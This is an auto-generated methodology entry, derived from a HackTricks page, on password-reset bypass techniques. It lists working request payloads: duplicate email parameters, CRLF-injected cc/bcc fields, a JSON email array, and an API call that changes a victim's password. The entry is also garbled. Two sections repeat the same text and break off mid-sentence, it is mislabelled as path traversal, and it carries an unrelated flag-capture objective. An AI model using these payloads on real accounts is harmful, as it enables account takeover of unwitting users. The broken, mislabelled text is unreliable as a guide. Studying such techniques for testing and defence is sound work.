# Reset/Forgotten Password Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-917CB6695C04A10D`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/reset-password.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/reset-password.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

The HTTP referer header may leak the password reset token if it's included in the URL. This can occur when a user clicks on a third-party website link after requesting a password reset. Impact: Potential account takeover via Cross-Site Request Forgery (CSRF) attacks. Exploitation: To check if a password reset token is leaking in the referer header, request a password reset to your email address and click the reset link provided. Do not change your password immediately. Instead, navigate to a third-party website (like Facebook or Twitter) while intercepting the requests using Burp Suite. Inspect the requests to see if the referer header contains the password reset token, as this could expose

## Concept

The HTTP referer header may leak the password reset token if it's included in the URL. This can occur when a user clicks on a third-party website link after requesting a password reset. Impact: Potential account takeover via Cross-Site Request Forgery (CSRF) attacks. Exploitation: To check if a password reset token is leaking in the referer header, request a password reset to your email address and click the reset link provided. Do not change your password immediately. Instead, navigate to a third-party website (like Facebook or Twitter) while intercepting the requests using Burp Suite. Inspect the requests to see if the referer header contains the password reset token, as this could expose

## Objective

Reproduce the documented solution for Reset/Forgotten Password Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Password Reset By Manipulating Email Parameter
- Changing Email And Password of any User through API Parameters

## Tools

burpsuite

## Phases

### analysis: **Password Reset By Manipulating Email Parameter**

Attackers can manipulate the password reset request by adding additional email parameters to divert the reset link. Add attacker email as second parameter using & Add attacker email as second parameter using %20 Add attacker email as second parameter using | Add attacker email as second parameter using cc Add attacker email as second parameter using bcc Add attacker email as second parameter using , Add attacker email as second parameter in json array Mitigation Steps: Properly parse and validat

**Expected:** POST /resetPassword
[...]
email=victim@email.com&email=attacker@email.com
...
POST /resetPassword
[...]
email=victim@email.com%20email=attacker@email.com
...
POST /resetPassword
[...]
email=victim@email.com|email=attacker@email.com
...
POST /resetPassword
[...]
email="victim@mail.tld%0a%0dcc:attacker@mail.tld"
...
POST /resetPassword
[...]
email="victim@mail.tld%0a%0dbcc:attacker@mail.tld"
...
POST /resetPassword
[...]
email="victim@mail.tld",email="attacker@mail.tld"
...
POST /resetPassword
[...]
{"email":["victim@mail.tld","atracker@mail.tld"]}

### analysis: **Changing Email And Password of any User through API Parameters**

Attackers can modify email and password parameters in API requests to change account credentials. Mitigation Steps: Ensure strict parameter validation and authentication checks. Implement robust logging and monitoring to detect and respond to suspicious activities. Reference: Full Account Takeover via API Parameter Manipulation

**Expected:** POST /api/changepass
[...]
("form": {"email":"victim@email.tld","password":"12345678"})

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/reset-password.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/reset-password.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
